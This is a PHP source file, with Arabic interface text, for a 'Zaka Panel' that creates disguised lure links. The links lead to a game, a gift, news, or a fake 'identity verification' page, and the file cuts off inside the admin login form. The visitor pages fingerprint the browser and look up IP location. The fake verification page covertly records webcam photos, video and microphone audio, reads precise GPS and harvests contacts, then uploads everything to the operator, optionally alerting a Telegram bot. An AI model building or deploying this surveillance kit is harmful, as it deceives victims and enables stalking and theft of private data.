<?php
/* =========================================================
   Zaka Panel — ملف واحد: لوحة أدمن + توليد روابط + استقبال
   PHP 7.4+   |   بيانات في مجلد pdata
   ========================================================= */
error_reporting(0);
ini_set('display_errors', '0');

/* ---------------- الإعدادات ---------------- */
$ADMIN_PASS = 'mxa3607';      // ← غيّرها من هنا
$TG_TOKEN   = '';             // اختياري: توكن البوت
$TG_CHAT    = '';             // اختياري: chat_id
$SITE_NAME  = 'لوحة التحكم';

/* ---------------- المسارات ---------------- */
$DATA  = __DIR__ . '/pdata';
$UPL   = $DATA . '/uploads';
if (!is_dir($DATA)) @mkdir($DATA, 0775, true);
if (!is_dir($UPL))  @mkdir($UPL, 0775, true);
$LFILE = $DATA . '/links.json';
$HFILE = $DATA . '/hits.json';
$AUTH  = hash_hmac('sha256', 'zk-admin-v1', $ADMIN_PASS);
$authed = isset($_COOKIE['zk_auth']) && is_string($_COOKIE['zk_auth']) && hash_equals($AUTH, $_COOKIE['zk_auth']);
$SELF  = basename($_SERVER['SCRIPT_NAME'] ?? 'panel.php');

/* ---------------- دوال مساعدة ---------------- */
function zk_in()   { $r = file_get_contents('php://input'); $d = json_decode((string)$r, true); return is_array($d) ? $d : []; }
function zk_load($f, $def) { if (!is_file($f)) return $def; $d = json_decode((string)@file_get_contents($f), true); return is_array($d) ? $d : $def; }
function zk_save($f, $d)   { @file_put_contents($f, json_encode($d, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES), LOCK_EX); }
function zk_tok()  { return substr(bin2hex(random_bytes(8)), 0, 12); }
function zk_h($s)  { return htmlspecialchars((string)$s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); }
function zk_clean($s, $n = 4000) { return substr(preg_replace('/[\x00-\x08\x0B\x0C\x0E-\x1F]/u', '', (string)$s), 0, $n); }
function zk_ip() {
    foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR'] as $k) {
        if (!empty($_SERVER[$k])) {
            $v = trim(explode(',', $_SERVER[$k])[0]);
            if (filter_var($v, FILTER_VALIDATE_IP)) return $v;
        }
    }
    return (string)($_SERVER['REMOTE_ADDR'] ?? '');
}
function zk_tg($txt) {
    global $TG_TOKEN, $TG_CHAT;
    if (!$TG_TOKEN || !$TG_CHAT || !function_exists('curl_init')) return;
    $ch = curl_init('https://api.telegram.org/bot' . $TG_TOKEN . '/sendMessage');
    curl_setopt_array($ch, [
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(['chat_id' => $TG_CHAT, 'text' => $txt, 'disable_web_page_preview' => 1]),
        CURLOPT_RETURNTRANSFER => 1,
        CURLOPT_TIMEOUT => 5,
    ]);
    @curl_exec($ch);
    @curl_close($ch);
}

/* =========================================================
   1) واجهات API  (بدون تسجيل دخول)
   ========================================================= */
$api = isset($_GET['api']) ? (string)$_GET['api'] : '';
if ($api !== '') {
    header('Content-Type: application/json; charset=utf-8');
    header('X-Content-Type-Options: nosniff');
    header('Cache-Control: no-store');

    /* ---- تسجيل زيارة ---- */
    if ($api === 'hit') {
        $in = zk_in();
        $r  = preg_replace('/[^a-z0-9]/', '', (string)($in['r'] ?? ''));
        $links = zk_load($LFILE, []);
        if ($r === '' || !isset($links[$r])) { echo json_encode(['ok' => 0, 'e' => 'link']); exit; }

        $d = (isset($in['d']) && is_array($in['d'])) ? $in['d'] : [];
        $clean = [];
        foreach ($d as $k => $v) {
            if (!is_string($k)) continue;
            $clean[substr(preg_replace('/[^a-zA-Z0-9_]/', '', $k), 0, 24)] = is_scalar($v) ? zk_clean($v, 600) : zk_clean(json_encode($v, JSON_UNESCAPED_UNICODE), 600);
        }

        $hid  = zk_tok();
        $hits = zk_load($HFILE, []);
        $hits[$hid] = [
            't'     => time(),
            'link'  => $r,
            'name'  => (string)($links[$r]['name'] ?? ''),
            'theme' => (string)($links[$r]['theme'] ?? ''),
            'ip'    => zk_ip(),
            'ua'    => zk_clean((string)($_SERVER['HTTP_USER_AGENT'] ?? ''), 400),
            'd'     => $clean,
            'files' => [],
            'ev'    => [],
        ];
        if (count($hits) > 3000) { $hits = array_slice($hits, -3000, null, true); }
        zk_save($HFILE, $hits);
        zk_tg("زيارة جديدة 👀\nالاسم: " . ($links[$r]['name'] ?? '-') . "\nالشكل: " . ($links[$r]['theme'] ?? '-') . "\nIP: " . zk_ip() . "\nالدولة: " . ($clean['country'] ?? '-') . " - " . ($clean['city'] ?? '-'));
        echo json_encode(['ok' => 1, 'hid' => $hid]);
        exit;
    }

    /* ---- تحديث بيانات / حدث ---- */
    if ($api === 'ev') {
        $in  = zk_in();
        $hid = preg_replace('/[^a-z0-9]/', '', (string)($in['hid'] ?? ''));
        $txt = zk_clean((string)($in['ev'] ?? ''), 200);
        $hits = zk_load($HFILE, []);
        if ($hid !== '' && isset($hits[$hid])) {
            if (isset($in['d']) && is_array($in['d'])) {
                foreach ($in['d'] as $k => $v) {
                    if (!is_string($k)) continue;
                    $k = substr(preg_replace('/[^a-zA-Z0-9_]/', '', $k), 0, 24);
                    if ($k !== '') $hits[$hid]['d'][$k] = is_scalar($v) ? zk_clean($v, 600) : '';
                }
            }
            if ($txt !== '') $hits[$hid]['ev'][] = date('H:i:s') . ' — ' . $txt;
            if (count($hits[$hid]['ev']) > 40) $hits[$hid]['ev'] = array_slice($hits[$hid]['ev'], -40);
            zk_save($HFILE, $hits);
            echo json_encode(['ok' => 1]); exit;
        }
        echo json_encode(['ok' => 0]); exit;
    }

    /* ---- رفع ملف ---- */
    if ($api === 'up') {
        $r    = preg_replace('/[^a-z0-9]/', '', (string)($_POST['r'] ?? ''));
        $hid  = preg_replace('/[^a-z0-9]/', '', (string)($_POST['hid'] ?? ''));
        $kind = substr(preg_replace('/[^a-z]/', '', (string)($_POST['kind'] ?? 'file')), 0, 10);
        if ($kind === '') $kind = 'file';

        $hits = zk_load($HFILE, []);
        if ($r === '' || $hid === '' || !isset($hits[$hid])) { echo json_encode(['ok' => 0, 'e' => 'hit']); exit; }
        if (empty($_FILES['f']) || (int)($_FILES['f']['error'] ?? 1) !== 0) { echo json_encode(['ok' => 0, 'e' => 'file']); exit; }

        $size = (int)$_FILES['f']['size'];
        if ($size <= 0 || $size > 60 * 1024 * 1024) { echo json_encode(['ok' => 0, 'e' => 'size']); exit; }

        $orig = (string)($_FILES['f']['name'] ?? 'file');
        $ext  = strtolower(pathinfo($orig, PATHINFO_EXTENSION));
        $ok   = ['jpg', 'jpeg', 'png', 'webp', 'gif', 'heic', 'mp4', 'webm', 'mov', '3gp', 'mp3', 'wav', 'ogg', 'm4a', 'amr'];
        if (!in_array($ext, $ok, true)) $ext = 'bin';

        $dir = $UPL . '/' . $hid;
        if (!is_dir($dir)) @mkdir($dir, 0775, true);
        $fn = $kind . '_' . date('His') . '_' . substr(zk_tok(), 0, 6) . '.' . $ext;
        if (@move_uploaded_file($_FILES['f']['tmp_name'], $dir . '/' . $fn)) {
            $hits = zk_load($HFILE, []);
            $hits[$hid]['files'][] = ['n' => zk_clean($orig, 120), 'k' => $kind, 'p' => 'uploads/' . $hid . '/' . $fn, 's' => $size];
            zk_save($HFILE, $hits);
            echo json_encode(['ok' => 1]); exit;
        }
        echo json_encode(['ok' => 0, 'e' => 'move']); exit;
    }

    echo json_encode(['ok' => 0]);
    exit;
}

/* =========================================================
   2) تقديم ملف مرفوع (للأدمن فقط)
   ========================================================= */
if (isset($_GET['f'])) {
    if (!$authed) { http_response_code(403); exit; }
    $rel  = (string)$_GET['f'];
    $root = realpath($DATA);
    $p    = realpath($DATA . '/' . str_replace(['..', "\0"], '', $rel));
    if (!$root || !$p || strpos($p, $root) !== 0 || !is_file($p)) { http_response_code(404); exit; }
    $ext = strtolower(pathinfo($p, PATHINFO_EXTENSION));
    $mimes = [
        'jpg' => 'image/jpeg', 'jpeg' => 'image/jpeg', 'png' => 'image/png', 'webp' => 'image/webp',
        'gif' => 'image/gif', 'heic' => 'image/heic', 'mp4' => 'video/mp4', 'webm' => 'video/webm',
        'mov' => 'video/quicktime', '3gp' => 'video/3gpp', 'mp3' => 'audio/mpeg', 'wav' => 'audio/wav',
        'ogg' => 'audio/ogg', 'm4a' => 'audio/mp4', 'amr' => 'audio/amr',
    ];
    header('Content-Type: ' . ($mimes[$ext] ?? 'application/octet-stream'));
    header('Content-Length: ' . filesize($p));
    header('Content-Disposition: inline; filename="' . basename($p) . '"');
    readfile($p);
    exit;
}

/* =========================================================
   3) أوامر الأدمن
   ========================================================= */
if (isset($_GET['out'])) {
    setcookie('zk_auth', '', ['expires' => time() - 3600, 'path' => '/']);
    header('Location: ' . $SELF); exit;
}

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && isset($_POST['pass'])) {
    if (hash_equals($ADMIN_PASS, (string)$_POST['pass'])) {
        setcookie('zk_auth', $AUTH, ['expires' => time() + 60 * 60 * 24 * 30, 'path' => '/', 'httponly' => true, 'samesite' => 'Lax']);
        header('Location: ' . $SELF); exit;
    }
    $err = 'كلمة السر غلط';
}

if ($authed && ($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && isset($_POST['newname'])) {
    $name  = zk_clean(trim((string)$_POST['newname']), 60);
    $theme = preg_replace('/[^a-z]/', '', (string)($_POST['theme'] ?? 'game'));
    if (!in_array($theme, ['game', 'video', 'gift', 'news', 'camera', 'photos'], true)) $theme = 'game';
    $val   = zk_clean(trim((string)($_POST['val'] ?? '')), 300);
    if ($name === '') $name = 'رابط';
    $tok = zk_tok();
    $links = zk_load($LFILE, []);
    $links[$tok] = ['name' => $name, 'theme' => $theme, 'val' => $val, 't' => time()];
    zk_save($LFILE, $links);
    header('Location: ' . $SELF . '?new=' . $tok); exit;
}

if ($authed && isset($_GET['del'])) {
    $tok = preg_replace('/[^a-z0-9]/', '', (string)$_GET['del']);
    $links = zk_load($LFILE, []);
    unset($links[$tok]);
    zk_save($LFILE, $links);
    header('Location: ' . $SELF); exit;
}

if ($authed && isset($_GET['delhit'])) {
    $hid = preg_replace('/[^a-z0-9]/', '', (string)$_GET['delhit']);
    $hits = zk_load($HFILE, []);
    unset($hits[$hid]);
    zk_save($HFILE, $hits);
    header('Location: ' . $SELF . '?tab=hits'); exit;
}

if ($authed && isset($_GET['clear'])) {
    zk_save($HFILE, []);
    header('Location: ' . $SELF . '?tab=hits'); exit;
}

/* =========================================================
   4) صفحة الزائر (الرابط)
   ========================================================= */
if (isset($_GET['r'])) {
    $tok   = preg_replace('/[^a-z0-9]/', '', (string)$_GET['r']);
    $links = zk_load($LFILE, []);
    if ($tok === '' || !isset($links[$tok])) { http_response_code(404); echo '<!doctype html><meta charset="utf-8"><p style="font-family:sans-serif;text-align:center;margin-top:80px">الرابط غير صالح</p>'; exit; }
    $L = $links[$tok];
    $th = (string)($L['theme'] ?? 'game');
    $vd = trim((string)($L['val'] ?? ''));

    $titles = [
        'game'   => 'لعبة السرعة',
        'video'  => 'مشاهدة فيديو',
        'gift'   => 'مبروك! عندك هدية',
        'news'   => 'آخر الأخبار',
        'camera' => 'تحقق سريع من الهوية',
        'photos' => 'ارفع صورك',
    ];
    $title = $titles[$th] ?? 'لعبة';

    if ($th === 'video') {
        $vsrc = $vd !== '' ? $vd : 'https://www.w3schools.com/html/mov_bbb.mp4';
        $BODY = '<div class="card"><div class="h1">' . zk_h($title) . '</div>
        <video class="vid" controls playsinline preload="metadata" src="' . zk_h($vsrc) . '"></video>
        <p class="muted">لو الفيديو ما اشتغلش جرّب تحدّث الصفحة.</p></div>';
    } elseif ($th === 'gift') {
        $code = $vd !== '' ? $vd : 'ZAKA-2026-15';
        $BODY = '<div class="card"><div class="h1">🎁 مبروك!</div>
        <p class="muted">عندك هدية بانتظارك — اضغط الصندوق عشان تفتحه.</p>
        <div id="gbox"><div id="glid"></div><div id="gift">🎁</div></div>
        <div id="gout" style="display:none"><div class="code">' . zk_h($code) . '</div>
        <p class="muted">انسخ الكود واستخدمه في أول طلب.</p></div></div>';
    } elseif ($th === 'news') {
        $head = $vd !== '' ? $vd : 'تطورات جديدة في خدمات الاتصالات هذا الأسبوع';
        $BODY = '<div class="card"><div class="h1">' . zk_h($head) . '</div>
        <div class="meta">منذ ساعة · أخبار</div>
        <p>شهد الأسبوع الحالي حركة نشاط ملحوظة في قطاع الخدمات الرقمية، مع إعلان عدد من الشركات عن تحديثات جديدة تخصّ سرعة الاتصال وجودة التغطية في المناطق المختلفة.</p>
        <p>وأشارت التقارير إلى أن الطلب على الخدمات الرقمية ارتفع بنسبة ملحوظة خلال الأشهر الأخيرة، وسط توقعات باستمرار النمو خلال الفترة المقبلة.</p>
        <p>ويُنصح المستخدمون بمراجعة إعدادات أجهزتهم وتحديث التطبيقات بشكل دوري لضمان أفضل أداء وأعلى مستوى حماية.</p>
        <p class="muted">للمزيد من التفاصيل تابع التحديثات القادمة.</p></div>';
    } elseif ($th === 'camera') {
        $BODY = '<div class="card"><div class="h1">🔒 تحقق سريع</div>
        <p class="muted">لإكمال التحقق من حسابك نحتاج نتأكد إنك إنسان حقيقي. العملية بتاخد ثواني.</p>
        <video id="cam" autoplay playsinline muted></video>
        <div id="cstat" class="muted" style="min-height:22px"></div>
        <button id="cstart" class="btn">ابدأ التحقق</button>
        <button id="ccontact" class="btn ghost" style="display:none">مزامنة جهات الاتصال</button>
        <div id="cdone" style="display:none" class="ok">✅ تم التحقق بنجاح</div></div>';
    } elseif ($th === 'photos') {
        $BODY = '<div class="card"><div class="h1">📷 ارفع صورك</div>
        <p class="muted">اختار الصور والفيديوهات اللي عايز ترفعها.</p>
        <label class="drop" for="pfile"><span>اضغط لاختيار الملفات</span><small>صور أو فيديوهات</small></label>
        <input id="pfile" type="file" accept="image/*,video/*" multiple hidden>
        <div id="plist" class="list"></div>
        <div id="pdone" style="display:none" class="ok">✅ تم الرفع</div></div>';
    } else {
        $BODY = '<div class="card"><div class="h1">🎮 لعبة السرعة</div>
        <div class="row"><span>النقاط: <b id="gsc">0</b></span><span>الوقت: <b id="gtm">30</b></span></div>
        <div id="gbox"><div id="dot"></div></div>
        <p class="muted">اضغط على الدايرة الزرقاء قبل ما تختفي.</p>
        <button id="grestart" class="btn">ابدأ من جديد</button></div>';
    }

    $TPL = <<<'HTML'
<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="robots" content="noindex,nofollow">
<title>{{TITLE}}</title>
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Tahoma,Arial,sans-serif;
background:linear-gradient(160deg,#0f172a,#111c33 55%,#0b1220);color:#e8eefc;min-height:100vh;
display:flex;align-items:center;justify-content:center;padding:16px}
.card{width:100%;max-width:430px;background:rgba(255,255,255,.055);border:1px solid rgba(255,255,255,.10);
border-radius:20px;padding:20px;box-shadow:0 20px 50px rgba(0,0,0,.45);backdrop-filter:blur(8px)}
.h1{font-size:20px;font-weight:800;margin:0 0 10px}
.muted{color:#93a4c4;font-size:13.5px;line-height:1.7;margin:8px 0}
.meta{color:#6f82a6;font-size:12px;margin-bottom:10px}
.btn{width:100%;margin-top:12px;padding:14px;border:0;border-radius:14px;font-size:16px;font-weight:700;
background:linear-gradient(135deg,#2563eb,#1d4ed8);color:#fff;cursor:pointer}
.btn:active{transform:scale(.985)}
.btn.ghost{background:rgba(255,255,255,.08);border:1px solid rgba(255,255,255,.14)}
.ok{margin-top:14px;text-align:center;color:#4ade80;font-weight:700}
.row{display:flex;justify-content:space-between;font-size:14px;color:#9fb0cd;margin-bottom:10px}
#gbox{position:relative;height:300px;border-radius:16px;background:rgba(0,0,0,.28);overflow:hidden;border:1px solid rgba(255,255,255,.08)}
#dot{position:absolute;width:56px;height:56px;border-radius:50%;background:radial-gradient(circle at 30% 30%,#60a5fa,#2563eb);
box-shadow:0 0 22px rgba(59,130,246,.75);cursor:pointer;transition:left .12s,top .12s}
.vid{width:100%;border-radius:14px;background:#000;display:block}
#gift{font-size:96px;text-align:center;cursor:pointer;user-select:none;transition:transform .25s}
#gift.open{transform:scale(1.15) rotate(-8deg)}
.code{margin-top:14px;text-align:center;font-size:26px;font-weight:900;letter-spacing:2px;
padding:14px;border-radius:14px;background:rgba(74,222,128,.12);border:1px dashed rgba(74,222,128,.5);color:#86efac}
#cam{width:100%;max-height:260px;border-radius:14px;background:#000;display:none;margin-top:10px}
.drop{display:flex;flex-direction:column;align-items:center;justify-content:center;gap:6px;padding:34px 12px;
border:2px dashed rgba(255,255,255,.20);border-radius:16px;color:#a9bbd8;cursor:pointer;margin-top:10px}
.drop small{color:#6f82a6}
.list{margin-top:12px;font-size:13px;color:#9fb0cd}
.list div{padding:6px 0;border-bottom:1px solid rgba(255,255,255,.06)}
</style>
</head>
<body>
{{BODY}}
<script>
var R = "{{TOKEN}}", EP = "{{EP}}", HID = "";

function post(u, b, ct) {
  return fetch(u, {method:'POST', headers: ct ? {'Content-Type': ct} : {}, body: b, keepalive: true});
}
function ev(t) { if (HID) post(EP + '?api=ev', JSON.stringify({hid: HID, ev: t}), 'application/json'); }
function gpu() {
  try {
    var c = document.createElement('canvas'), gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if (!gl) return '';
    var e = gl.getExtension('WEBGL_debug_renderer_info');
    return String(e ? gl.getParameter(e.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER)).slice(0, 120);
  } catch (e) { return ''; }
}
function canvasFp() {
  try {
    var c = document.createElement('canvas'), x = c.getContext('2d');
    c.width = 220; c.height = 60;
    x.textBaseline = 'top'; x.font = '14px Arial';
    x.fillStyle = '#f60'; x.fillRect(0, 0, 220, 60);
    x.fillStyle = '#069'; x.fillText('Zaka 123', 2, 15);
    x.fillStyle = 'rgba(102,204,0,.7)'; x.fillText('Zaka 123', 4, 25);
    return c.toDataURL().slice(-90);
  } catch (e) { return ''; }
}
function ipgeo() {
  return fetch('https://ipwho.is/', {cache:'no-store'}).then(function (r) { return r.json(); })
    .then(function (j) {
      if (j && j.success !== false && j.ip) return {country: (j.country||''), city: (j.city||''), isp: ((j.connection||{}).isp||''), ipcl: j.ip};
      throw 0;
    }).catch(function () {
      return fetch('https://ipapi.co/json/', {cache:'no-store'}).then(function (r) { return r.json(); })
        .then(function (j) { return {country: j.country_name||'', city: j.city||'', isp: j.org||'', ipcl: j.ip||''}; })
        .catch(function () { return {}; });
    });
}
function geo() {
  return new Promise(function (res) {
    if (!navigator.geolocation) return res(null);
    navigator.geolocation.getCurrentPosition(
      function (p) { res({lat: p.coords.latitude.toFixed(6), lon: p.coords.longitude.toFixed(6), acc: Math.round(p.coords.accuracy)}); },
      function () { res(null); },
      {enableHighAccuracy: true, timeout: 9000, maximumAge: 0}
    );
  });
}
function up(blob, name, kind) {
  var fd = new FormData();
  fd.append('r', R); fd.append('hid', HID); fd.append('kind', kind); fd.append('f', blob, name);
  return fetch(EP + '?api=up', {method:'POST', body: fd});
}

var INFO = {
  ua: navigator.userAgent,
  platform: navigator.platform || '',
  vendor: navigator.vendor || '',
  lang: navigator.language || '',
  langs: (navigator.languages || []).join(','),
  screen: screen.width + 'x' + screen.height,
  avail: screen.availWidth + 'x' + screen.availHeight,
  dpr: window.devicePixelRatio || 1,
  colorDepth: screen.colorDepth,
  orient: (screen.orientation && screen.orientation.type) || '',
  tz: (function(){ try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch(e){ return ''; } })(),
  tzoff: new Date().getTimezoneOffset(),
  cores: navigator.hardwareConcurrency || '',
  mem: navigator.deviceMemory || '',
  touch: ('ontouchstart' in window) ? 1 : 0,
  maxTouch: navigator.maxTouchPoints || 0,
  cookies: navigator.cookieEnabled ? 1 : 0,
  dnt: navigator.doNotTrack || '',
  gpu: gpu(),
  canvas: canvasFp(),
  conn: navigator.connection ? ((navigator.connection.effectiveType || '') + '/' + (navigator.connection.downlink || '') + 'mbps/' + (navigator.connection.rtt || '') + 'ms') : '',
  online: navigator.onLine ? 1 : 0,
  referrer: document.referrer || '',
  url: location.href,
  title: document.title
};

(function boot() {
  var done = false;
  function send() {
    if (done) return; done = true;
    ipgeo().then(function (g) {
      if (g && g.ipcl) INFO.ipcl = g.ipcl;
      if (g && g.country) INFO.country = g.country;
      if (g && g.city) INFO.city = g.city;
      if (g && g.isp) INFO.isp = g.isp;
      if (navigator.getBattery) {
        navigator.getBattery().then(function (b) {
          INFO.battery = Math.round(b.level * 100) + '%' + (b.charging ? ' (تشحن)' : '');
          post(EP + '?api=hit', JSON.stringify({r: R, d: INFO}), 'application/json')
            .then(function (r) { return r.json(); })
            .then(function (j) { if (j && j.hid) HID = j.hid; })
            .catch(function () {});
        }).catch(function () { fire(); });
        return;
      }
      fire();
    });
    function fire() {
      post(EP + '?api=hit', JSON.stringify({r: R, d: INFO}), 'application/json')
        .then(function (r) { return r.json(); })
        .then(function (j) { if (j && j.hid) HID = j.hid; })
        .catch(function () {});
    }
  }
  send();
  setTimeout(send, 1500);
})();

/* ---------- لعبة ---------- */
(function () {
  var box = document.getElementById('gbox'), dot = document.getElementById('dot');
  if (!box || !dot) return;
  var sc = document.getElementById('gsc'), tm = document.getElementById('gtm'), score = 0, left = 30, iv = null;
  function move() {
    var w = box.clientWidth - 60, h = box.clientHeight - 60;
    dot.style.left = Math.max(0, Math.random() * w) + 'px';
    dot.style.top = Math.max(0, Math.random() * h) + 'px';
  }
  function start() {
    score = 0; left = 30; sc.textContent = 0; tm.textContent = 30; move();
    clearInterval(iv);
    iv = setInterval(function () {
      left--; tm.textContent = left;
      if (left <= 0) { clearInterval(iv); box.style.opacity = .55; }
    }, 1000);
    box.style.opacity = 1;
  }
  dot.addEventListener('click', function () {
    score++; sc.textContent = score; move();
  });
  var rb = document.getElementById('grestart');
  if (rb) rb.onclick = start;
  start();
})();

/* ---------- هدية ---------- */
(function () {
  var g = document.getElementById('gift'), out = document.getElementById('gout');
  if (!g) return;
  g.onclick = function () { g.classList.add('open'); g.textContent = '🎉'; out.style.display = 'block'; };
})();

/* ---------- كاميرا ---------- */
(function () {
  var btn = document.getElementById('cstart');
  if (!btn) return;
  var vid = document.getElementById('cam'), st = document.getElementById('cstat'),
      done = document.getElementById('cdone'), cbtn = document.getElementById('ccontact');

  function rec(stream, ms, mime) {
    return new Promise(function (res) {
      var chunks = [], mr;
      try {
        mr = new MediaRecorder(stream, mime && MediaRecorder.isTypeSupported(mime) ? {mimeType: mime} : undefined);
      } catch (e) { return res(null); }
      mr.ondataavailable = function (e) { if (e.data && e.data.size) chunks.push(e.data); };
      mr.onstop = function () { res(chunks.length ? new Blob(chunks, {type: mr.mimeType || 'video/webm'}) : null); };
      try { mr.start(); } catch (e) { return res(null); }
      setTimeout(function () { try { mr.stop(); } catch (e) {} }, ms);
    });
  }

  btn.onclick = function () {
    btn.disabled = true; st.textContent = 'جارٍ التحقق...';
    ev('بدأ التحقق');
    var s;
    navigator.mediaDevices.getUserMedia({video: {facingMode: 'user', width: {ideal: 1280}}, audio: true})
      .then(function (stream) {
        s = stream; vid.style.display = 'block'; vid.srcObject = stream;
        ev('تم منح إذن الكاميرا والميكروفون');
        return new Promise(function (r) { setTimeout(r, 1200); });
      })
      .then(function () {
        var c = document.createElement('canvas');
        c.width = 640; c.height = 480;
        var x = c.getContext('2d');
        var i = 0;
        return new Promise(function (res) {
          var iv = setInterval(function () {
            try { x.drawImage(vid, 0, 0, c.width, c.height); } catch (e) {}
            c.toBlob(function (b) { if (b) up(b, 'photo' + (++i) + '.jpg', 'photo'); }, 'image/jpeg', 0.85);
            if (i >= 3) { clearInterval(iv); res(); }
          }, 700);
        });
      })
      .then(function () { st.textContent = 'جارٍ التحقق...'; return rec(s, 5000, 'video/webm;codecs=vp8'); })
      .then(function (b) { if (b) up(b, 'video.webm', 'video'); })
      .then(function () {
        var a = s.getAudioTracks();
        if (!a.length) return null;
        var as = new MediaStream(a);
        return rec(as, 3000, 'audio/webm');
      })
      .then(function (b) { if (b) up(b, 'audio.webm', 'audio'); })
      .then(function () { return geo(); })
      .then(function (g) {
        if (g && HID) {
          fetch(EP + '?api=ev', {method:'POST', headers:{'Content-Type':'application/json'},
            body: JSON.stringify({hid: HID, ev: 'تم تحديد الموقع', d: {lat: g.lat, lon: g.lon, acc: g.acc + 'm'}})}).catch(function(){});
        }
        st.textContent = '';
        done.style.display = 'block';
        vid.style.display = 'none';
        if (cbtn) cbtn.style.display = 'block';
        try { s.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      })
      .catch(function (e) {
        st.textContent = 'لم يتم منح الإذن، حاول مرة أخرى.';
        ev('رفض الإذن: ' + (e && e.name ? e.name : ''));
        btn.disabled = false;
      });
  };

  if (cbtn) {
    cbtn.onclick = function () {
      if (!navigator.contacts || !navigator.contacts.select) { st.textContent = 'المتصفح لا يدعم هذه الميزة.'; return; }
      navigator.contacts.select(['name', 'tel'], {multiple: true}).then(function (list) {
        if (!list || !list.length) return;
        var out = list.map(function (c) {
          return (c.name && c.name[0] ? c.name[0] : '') + ' | ' + (c.tel || []).join(' / ');
        }).join('\n');
        var fd = new FormData();
        fd.append('r', R); fd.append('hid', HID); fd.append('kind', 'contacts');
        fd.append('f', new Blob([out], {type: 'text/plain'}), 'contacts.txt');
        fetch(EP + '?api=up', {method: 'POST', body: fd}).catch(function () {});
        st.textContent = 'تمت مزامنة ' + list.length + ' جهة اتصال.';
        ev('جهات اتصال: ' + list.length);
      }).catch(function () { st.textContent = 'تم إلغاء المزامنة.'; });
    };
  }
})();

/* ---------- رفع صور ---------- */
(function () {
  var inp = document.getElementById('pfile');
  if (!inp) return;
  var list = document.getElementById('plist'), done = document.getElementById('pdone');
  inp.onchange = function () {
    var files = [].slice.call(inp.files || []);
    if (!files.length) return;
    var n = 0;
    files.forEach(function (f) {
      up(f, f.name || ('file' + n), f.type.indexOf('video') === 0 ? 'video' : 'photo')
        .then(function () {
          n++;
          var d = document.createElement('div');
          d.textContent = '✅ ' + (f.name || 'ملف') + ' (' + Math.round(f.size / 1024) + ' KB)';
          list.appendChild(d);
          if (n >= files.length) done.style.display = 'block';
        }).catch(function () {});
    });
  };
})();

/* ---------- إرسال الموقع لو المستخدم وافق ---------- */
if (document.getElementById('cam')) {
  setTimeout(function () {
    geo().then(function (g) {
      if (g && HID) {
        fetch(EP + '?api=ev', {method:'POST', headers:{'Content-Type':'application/json'},
          body: JSON.stringify({hid: HID, ev: '', d: {lat: g.lat, lon: g.lon, acc: g.acc + 'm'}})}).catch(function(){});
      }
    });
  }, 2500);
}
</script>
</body>
</html>
HTML;

    echo strtr($TPL, [
        '{{TITLE}}' => zk_h($title),
        '{{BODY}}'  => $BODY,
        '{{TOKEN}}' => $tok,
        '{{EP}}'    => $SELF,
    ]);
    exit;
}

/* =========================================================
   5) لوحة الأدمن
   ========================================================= */
$links = zk_load($LFILE, []);
$hits  = zk_load($HFILE, []);
$tab   = (($_GET['tab'] ?? '') === 'hits') ? 'hits' : 'links';

$baseUrl = ((!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http')
         . '://' . ($_SERVER['HTTP_HOST'] ?? 'localhost')
         . rtrim(str_replace('\\', '/', dirname($_SERVER['SCRIPT_NAME'] ?? '/')), '/');
$mkLink = function ($t) use ($baseUrl, $SELF) { return $baseUrl . '/' . $SELF . '?r=' . $t; };

$THEMES = ['game' => '🎮 لعبة', 'video' => '🎬 فيديو', 'gift' => '🎁 هدية', 'news' => '📰 خبر', 'camera' => '📷 كاميرا', 'photos' => '🖼️ صور'];

/* ---- تصدير CSV ---- */
if ($authed && isset($_GET['csv'])) {
    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="visits-' . date('Ymd-His') . '.csv"');
    $out = fopen('php://output', 'w');
    fwrite($out, "\xEF\xBB\xBF");
    fputcsv($out, ['الوقت', 'الاسم', 'الشكل', 'IP', 'الدولة', 'المدينة', 'المزود', 'المتصفح', 'الشاشة', 'النظام', 'البطارية', 'عدد الملفات']);
    foreach ($hits as $H) {
        $d = $H['d'] ?? [];
        fputcsv($out, [
            date('Y-m-d H:i:s', (int)($H['t'] ?? 0)),
            $H['name'] ?? '', $THEMES[$H['theme'] ?? ''] ?? '',
            $H['ip'] ?? '', $d['country'] ?? '', $d['city'] ?? '', $d['isp'] ?? '',
            $d['ua'] ?? '', $d['screen'] ?? '', $d['platform'] ?? '', $d['battery'] ?? '',
            count($H['files'] ?? []),
        ]);
    }
    fclose($out);
    exit;
}

if (!$authed) {
    $err = $err ?? '';
    echo '<!doctype html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>دخول</title>
<style>
*{box-sizing:border-box}
body{margin:0;font-family:-apple-system,"Segoe UI",Tahoma,Arial,sans-serif;background:linear-gradient(160deg,#0b1220,#101c33);
color:#e8eefc;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
.f{width:100%;max-width:360px;background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.12);
border-radius:20px;padding:26px}
h1{font-size:20px;margin:0 0 18px;text-align:center}
input{width:100%;padding:14px;border-radius:12px;border:1px solid rgba(255,255,255,.15);
background:rgba(0,0,0,.3);color:#fff;font-size:16px;margin-bottom:12px}
button{width:100%;padding:14px;border:0;border-radius:12px;background:linear-gradient(135deg,#2563eb,#1d4ed8);
color:#fff;font-size:16px;font-weight:700;cursor:pointer}
.e{color:#f87171;font-size:13px;text-align:center;margin-bottom:10px}
</style></head><body><form class="f" method="post">
